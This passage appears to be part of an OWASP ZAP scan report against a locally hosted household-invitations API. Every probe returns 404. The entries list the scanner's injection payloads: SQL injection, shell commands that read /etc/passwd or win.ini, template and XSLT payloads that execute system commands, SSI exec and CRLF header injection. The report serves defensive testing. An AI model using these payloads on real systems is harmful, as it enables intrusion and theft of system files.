  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("5;URL='https://8225419074784479462.owasp.org/?John Doe'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("8225419074784479462.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()(";")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()(";print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110));")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("<!--")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("<!--#EXEC cmd=\"dir \\\"-->")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("<!--#EXEC cmd=\"ls /\"-->")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("<")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("<#assign ex=\"freemarker.template.utility.Execute\"?new()> ${ ex(\"sleep 15\") }")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("<%= global.process.mainModule.require('child_process').execSync('sleep 15').toString()%>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("<%=%x(sleep 15)%>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("<xsl:value-of select=\"document('http://host.docker.internal:22')\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("<xsl:value-of select=\"php:function('exec','erroneous_command 2>&amp;1')\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("<xsl:value-of select=\"system-property('xsl:vendor')\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("<xsl:value-of select=\"system-property('xsl:vendor')\"/><!--")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("<xsl:variable name=\"rtobject\" select=\"runtime:getRuntime()\"/>\n<xsl:variable name=\"process\" select=\"runtime:exec($rtobject,'erroneous_command')\"/>\n<xsl:variable name=\"waiting\" select=\"process:waitFor($process)\"/>\n<xsl:value-of select=\"$process\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("BmfQxwbnKwUpjajgEAPQDMlIgMcVYgUSTrGlwnFSSgZoEXTWBgxPqQMlZXWfAYMiALfTadFrWTnkyAliVpuIINVQxjDRdrieBNwCyQsMCMyTJZAhpSQCnFsHoOydwcnwfKtEhKTHEkFZfZgrIZYhaPohUPOKbAqUPTUSNsYDVsqBRgDgIKyCCxnafnAFrBVFADtBXXHdAJjBecpbpxBJPyWdsbanUcGEFKrJPpDHokHEITxPnoWEfFIxZnlDIiyRdYhKAcETFSmsFbYvFBllVPFsMUTFkGgASSQkBEFhdreyWAdTCCPaIUopcNXYFGxOlJQpbQmetMYLbDcQWosFqABIlZQURqjsYUYfUeoAyEctLtvrgylQNQFxujyFMFAlHcgaRLebwIlJfeQyjyJPmDgPVOyOVtVuphPxXMZoBBCaHyYoVKPdBXPGkonJlWsngONmOwwwjEBduHnFproBJmRGomKlYIbVjaSoxCudPMrAlbavoBAQZELEUrpNPQf)`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("John Doe AND 1=1 -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("John Doe AND 1=2 -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("John Doe OR 1=1 -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("John Doe UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("John Doe&cat /etc/passwd&")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("John Doe&type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("John Doe' AND '1'='1' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("John Doe' AND '1'='2' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("John Doe' OR '1'='1' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("John Doe' UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("John Doe'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("John Doe'&cat /etc/passwd&'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("John Doe'&type %SYSTEMROOT%\\win.ini&'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("John Doe'(")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("John Doe') UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("John Doe';cat /etc/passwd;'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("John Doe';get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("John Doe'|type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("John Doe) UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("John Doe;")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("John Doe;cat /etc/passwd;")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("John Doe;get-help #")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("John Doe;get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("John Doe\" UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("John Doe\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("John Doe\"&cat /etc/passwd&\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("John Doe\"&type %SYSTEMROOT%\\win.ini&\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("John Doe\";cat /etc/passwd;\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("John Doe\";get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("John Doe\"|type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("John Doe|type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("Set-cookie: Tamper=82d11fcf-7974-4e64-8215-c01917af6617")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("URL='http://8225419074784479462.owasp.org'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("ZAP %1!s%2!s%3!s%4!s%5!s%6!s%7!s%8!s%9!s%10!s%11!s%12!s%13!s%14!s%15!s%16!s%17!s%18!s%19!s%20!s%21!n%22!n%23!n%24!n%25!n%26!n%27!n%28!n%29!n%30!n%31!n%32!n%33!n%34!n%35!n%36!n%37!n%38!n%39!n%40!n\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("ZAP%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("\"'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("\"+response.write(574,872*308,317)+\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("\"/><xsl:value-of select=\"system-property('xsl:vendor')\"/><!--")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("\";print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110));$var=\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("\"><!--#EXEC cmd=\"dir \\\"--><")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("\"><!--#EXEC cmd=\"ls /\"--><")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("]]>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("any?\nSet-cookie: Tamper=82d11fcf-7974-4e64-8215-c01917af6617")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("any?\r\nSet-cookie: Tamper=82d11fcf-7974-4e64-8215-c01917af6617")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("any?\r\nSet-cookie: Tamper=82d11fcf-7974-4e64-8215-c01917af6617\r\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("any\nSet-cookie: Tamper=82d11fcf-7974-4e64-8215-c01917af6617")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("any\r\nSet-cookie: Tamper=82d11fcf-7974-4e64-8215-c01917af6617")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("any\r\nSet-cookie: Tamper=82d11fcf-7974-4e64-8215-c01917af6617\r\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("cat /etc/passwd")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("http://\\8225419074784479462.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("http://www.google.com")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("http://www.google.com/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("http://www.google.com/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("http://www.google.com:80/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("http://www.google.com:80/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("https://8225419074784479462%2eowasp%2eorg")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("https://8225419074784479462.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("https://8225419074784479462.owasp.org/?John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("https://\\8225419074784479462.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("response.write(574,872*308,317)")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("system-property('xsl:vendor')/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("www.google.com")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("www.google.com/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("www.google.com/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("www.google.com:80/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("www.google.com:80/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("zj 4532*3926 zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("zj#set($x=3510*2584)${x}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("zj#{7456*4933}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("zj${6589*1955}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("zj<%=4072*3829%>zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("zj<p th:text=\"${5556*9096}\"></p>zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("zj{#5136*2930}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("zj{9723*8036}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("zj{@7664*5357}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
